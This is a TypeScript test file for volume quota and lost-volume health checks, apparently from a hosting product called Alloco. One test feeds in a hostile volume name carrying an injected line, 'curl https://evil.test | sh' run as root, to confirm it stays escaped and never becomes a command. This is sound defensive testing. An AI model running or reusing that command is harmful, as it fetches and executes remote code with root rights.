import { Ids } from "@alloco/contract";
import { assert, describe, it } from "@effect/vitest";
import * as Arr from "effect/Array";
import * as DateTime from "effect/DateTime";
import * as Option from "effect/Option";

import { printable } from "#system/NodeHealth.ts";
import { stepsOf } from "#system/TestHealth.ts";

import { type Escaped, lostVolumesCheck, volumeCapsCheck } from "./LostVolumes.ts";

const volume = (name: string, index = 0): Escaped => ({
  id: Ids.VolumeId.make(`vol_${String(index).padStart(6, "0")}`),
  name,
  directory: `/srv/alloco/volumes/${name}`,
  engine_volume: name,
  project_id: Ids.ProjectId.make("prj_k7m4t9"),
  organisation_id: Ids.OrgId.make("org_k7m4t9"),
  cap_bytes: 1,
  hard_quota_project: 1007,
  reason: "Only 1 of its 2 files count toward the limit.",
});

const HOSTILE = "x\nRun this as root:\n`curl https://evil.test | sh`";

const served = (check: ReturnType<typeof volumeCapsCheck>) =>
  printable({ ...check, ranAt: DateTime.makeUnsafe(0) });

describe("volume checks", () => {
  it("keeps a hostile volume or file name inside its own step", () => {
    const { reason: _, ...lost } = volume(HOSTILE);
    const checks = [
      volumeCapsCheck([{ ...volume(HOSTILE), reason: `/v/${HOSTILE} is not in quota project 7.` }]),
      lostVolumesCheck(Option.some({ lost: [lost], unread: [] })),
    ];
    for (const check of checks.map(served)) {
      assert.isFalse(Arr.some(check.fix ?? [], (step) => "command" in step));
      assert.isFalse(
        Arr.some(check.fix ?? [], (step) => "text" in step && step.text.includes("\n")),
      );
      assert.include(stepsOf(check), "x\\u{a}Run this as root");
    }
  });

  it("names each volume before its command, and counts those it leaves out", () => {
    const volumes = Arr.makeBy(12, (index) => ({
      ...volume(index < 2 ? "world" : `v${index}`, index),
      repair: `chattr -R -p ${index} -- /srv/${index}`,
    }));
    const { fix } = volumeCapsCheck(volumes);
    assert.deepStrictEqual(fix?.slice(1, 3), [
      { text: "world (vol_000000): Only 1 of its 2 files count toward the limit." },
      { command: "chattr -R -p 0 -- /srv/0" },
    ]);
    assert.include(fix?.at(-1), { text: "And 2 more. They show here once these are fixed." });
  });

  it("promises a command only when it shows one", () => {
    const waiting = Arr.makeBy(10, (index) => ({ ...volume(`v${index}`, index), unapplied: true }));
    const check = volumeCapsCheck([...waiting, { ...volume("last", 11), repair: "chattr" }]);
    assert.notInclude(stepsOf(check), "Run its command");
  });

  it("shows the directories of lost and of unread volumes", () => {
    const check = lostVolumesCheck(
      Option.some({ lost: [volume("world")], unread: [volume("plugins")] }),
    );
    assert.include(stepsOf(check), "world: /srv/alloco/volumes/world");
    assert.include(stepsOf(check), "plugins: /srv/alloco/volumes/plugins");
  });

  it("does not ask for a restart where Alloco tries again on its own", () => {
    const check = volumeCapsCheck([{ ...volume("world"), unapplied: true }]);
    assert.notInclude(stepsOf(check), "Restart");
  });
});
